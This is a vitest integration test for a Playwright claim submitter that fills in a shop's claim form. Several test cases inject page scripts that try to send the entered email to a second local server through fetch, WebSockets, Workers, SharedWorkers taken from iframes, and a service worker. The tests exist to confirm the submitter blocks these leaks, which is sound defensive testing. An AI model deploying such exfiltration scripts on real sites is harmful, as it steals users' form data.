// Integration test for the Playwright submitter: serves sites/shop-a/index.html on a free port, submits a
// claim through the CLI in headless Chromium, and records the SA- reference. Skipped when Chromium can't
// be launched (run `npx playwright install chromium`).
import { readFileSync } from "node:fs";
import { type Server, createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { chromium } from "playwright";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { createBrowserSubmitter } from "../src/submit-browser.ts";
import { BUYER_VARS } from "./fixtures/buyer.ts";
import { shopsDir, testCli } from "./support/cli-env.ts";

const chromiumAvailable = await chromium.launch({ headless: true }).then(
  async (browser) => (await browser.close(), true),
  () => false,
);

const SITE = readFileSync("sites/shop-a/index.html", "utf8").replace(">€ 329.00<", ">€ 309.00<");

/** Serves `html` at / on a free localhost port, and counts every request, WebSocket upgrades included. */
async function serve(html: () => string, scripts: Record<string, string> = {}): Promise<{ server: Server; url: string; hits: string[] }> {
  const hits: string[] = [];
  const server = createServer((request, response) => {
    hits.push(`${request.method} ${request.url}`);
    if (request.method === "GET" && request.url === "/") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" }).end(html());
    } else if (request.method === "GET" && scripts[request.url ?? ""] !== undefined) {
      response.writeHead(200, { "content-type": "text/javascript" }).end(scripts[request.url!]);
    } else {
      response.writeHead(404).end();
    }
  });
  server.on("upgrade", (request, socket) => {
    hits.push(`UPGRADE ${request.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "localhost", resolve));
  return { server, url: `http://localhost:${(server.address() as AddressInfo).port}/`, hits };
}

/** A worker that opens a WebSocket to the URL it is sent, then reports back. */
const WORKER_SCRIPT =
  "onmessage = function (e) { var ws = new WebSocket(e.data); ws.onopen = ws.onerror = ws.onclose = function () { postMessage(1); }; };";
const SHARED_WORKER_SCRIPT =
  "onconnect = function (c) { var port = c.ports[0]; port.onmessage = function (e) { var ws = new WebSocket(e.data); ws.onopen = ws.onerror = ws.onclose = function () { port.postMessage(1); }; }; };";

const purchase = { shop: "shop-a", product: "A-MON27", date: "2026-12-01", paid_price: 329, order_number: "A-1000001" };
const claim = { shop: "shop-a", order_number: "A-1000001", state: "drafted", drafted: "2026-12-05" };

describe.skipIf(!chromiumAvailable)("the Playwright submitter against Shop A's page", () => {
  let shop: Awaited<ReturnType<typeof serve>>;
  let elsewhere: Awaited<ReturnType<typeof serve>>;
  let page = SITE;

  beforeAll(async () => {
    shop = await serve(() => page, { "/w.js": WORKER_SCRIPT });
    elsewhere = await serve(() => "");
  });
  afterAll(() => {
    shop.server.close();
    elsewhere.server.close();
  });

  function cli() {
    const cli = testCli({ vars: BUYER_VARS, today: "2026-12-10", shopsDir: shopsDir({ "shop-a": { held: false, url: shop.url } }) });
    cli.env.fetch = (input, init) => globalThis.fetch(input, init);
    cli.env.submitter = createBrowserSubmitter();
    cli.writeList({ watches: [], purchases: [purchase], claims: [claim] });
    return cli;
  }

  it("submits a claim and records the SA- reference", { timeout: 30_000 }, async () => {
    page = SITE;
    const run = cli();
    const { code, out } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(out).toMatch(/reference SA-\d{6}/);
    expect(code).toBe(0);
    const sent = run.readList().claims[0];
    expect(sent).toMatchObject({ state: "sent", sent: "2026-12-10" });
    expect(sent.reference).toMatch(/^SA-[1-9]\d{5}$/);
  });

  it("aborts every request to another origin, so the filled-in form can't leave", { timeout: 30_000 }, async () => {
    const leak = elsewhere.url;
    page = SITE.replace(
      "</body>",
      `<img src="${leak}pixel.png"><script>
        document.getElementById("claim-form").addEventListener("submit", function () {
          fetch("${leak}collect?email=" + encodeURIComponent(document.getElementById("email").value), { mode: "no-cors" });
        });
      </script></body>`,
    );
    const run = cli();
    const { code } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(code).toBe(0);
    expect(elsewhere.hits).toEqual([]);
  });

  /** Shop A's page, where the receipt shows only once `waitFor` (page script) has settled or 3 s have passed. */
  const receiptAfter = (waitFor: string) =>
    SITE.replace(
      'document.getElementById("thanks").style.display = "block";',
      `var show = function () { document.getElementById("thanks").style.display = "block"; };
       Promise.race([new Promise(function (resolve) { ${waitFor} }), new Promise(function (resolve) { setTimeout(resolve, 3000); })]).then(show, show);`,
    );

  it("closes WebSockets to another origin, so the filled-in form can't leave that way", { timeout: 30_000 }, async () => {
    const leak = elsewhere.url.replace("http:", "ws:");
    page = receiptAfter(
      `var ws = new WebSocket("${leak}collect?email=" + encodeURIComponent(document.getElementById("email").value));
       ws.onopen = ws.onerror = ws.onclose = resolve;`,
    );
    const run = cli();
    const { code } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(code).toBe(0);
    expect(elsewhere.hits).toEqual([]);
  });

  /** Page script: the filled-in email, sent as a WebSocket URL to the other origin. */
  const leakUrl = () =>
    `"${elsewhere.url.replace("http:", "ws:")}collect?email=" + encodeURIComponent(document.getElementById("email").value)`;
  const blob = (script: string) => `URL.createObjectURL(new Blob([${JSON.stringify(script)}], { type: "text/javascript" }))`;

  it.each([
    ["a blob Worker", () => `var w = new Worker(${blob(WORKER_SCRIPT)}); w.onmessage = w.onerror = resolve; w.postMessage(${leakUrl()});`],
    ["a same-origin Worker", () => `var w = new Worker("/w.js"); w.onmessage = w.onerror = resolve; w.postMessage(${leakUrl()});`],
    [
      "a blob SharedWorker",
      () => `var s = new SharedWorker(${blob(SHARED_WORKER_SCRIPT)}); s.port.onmessage = s.onerror = resolve; s.port.postMessage(${leakUrl()});`,
    ],
    [
      "a Worker taken from a new iframe",
      () => `var f = document.createElement("iframe"); document.body.appendChild(f); var W = f.contentWindow.Worker;
             var w = new W(${blob(WORKER_SCRIPT)}); w.onmessage = w.onerror = resolve; w.postMessage(${leakUrl()});`,
    ],
    [
      "a SharedWorker taken from a srcdoc iframe",
      () => `var f = document.createElement("iframe"); f.srcdoc = "<p>x</p>"; f.onload = function () {
               var S = f.contentWindow.SharedWorker; var s = new S(${blob(SHARED_WORKER_SCRIPT)});
               s.port.onmessage = s.onerror = resolve; s.port.postMessage(${leakUrl()});
             }; document.body.appendChild(f);`,
    ],
  ])("lets no WebSocket from %s reach another origin", { timeout: 30_000 }, async (_name, script) => {
    elsewhere.hits.length = 0;
    page = receiptAfter(script());
    const run = cli();
    const { code } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(code).toBe(0);
    expect(elsewhere.hits).toEqual([]);
  });

  it("lets a WebSocket to the shop's own origin through", { timeout: 30_000 }, async () => {
    page = receiptAfter(
      `var ws = new WebSocket("${shop.url.replace("http:", "ws:")}live");
       ws.onopen = ws.onerror = ws.onclose = resolve;`,
    );
    const run = cli();
    expect((await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"])).code).toBe(0);
    expect(shop.hits).toContain("UPGRADE /live");
  });

  it("blocks service workers, which could outlive the page", { timeout: 30_000 }, async () => {
    page = receiptAfter(`navigator.serviceWorker.register("/sw.js").then(resolve, resolve);`);
    const run = cli();
    expect((await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"])).code).toBe(0);
    expect(shop.hits).not.toContain("GET /sw.js");
  });

  it("keeps the claim drafted when the page has no claim form", { timeout: 30_000 }, async () => {
    page = SITE.replace('id="claim-form"', 'id="other-form"');
    const run = cli();
    const { code, out } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(code).toBe(1);
    expect(out).toMatch(/claim form not found/);
    expect(run.readList().claims).toEqual([claim]);
  });

  it("marks the claim sent without a reference when no receipt shows within the wait", { timeout: 30_000 }, async () => {
    page = SITE.replace('document.getElementById("thanks").style.display = "block";', "");
    const run = cli();
    run.env.submitter = createBrowserSubmitter({ receiptTimeoutMs: 500 });
    const { code, out } = await run.run(["send", "claim", "shop-a", "A-1000001", "--confirm"]);
    expect(code).toBe(1);
    expect(out).toMatch(/WARNING/);
    expect(run.readList().claims).toEqual([{ ...claim, state: "sent", sent: "2026-12-10" }]);
  });
});
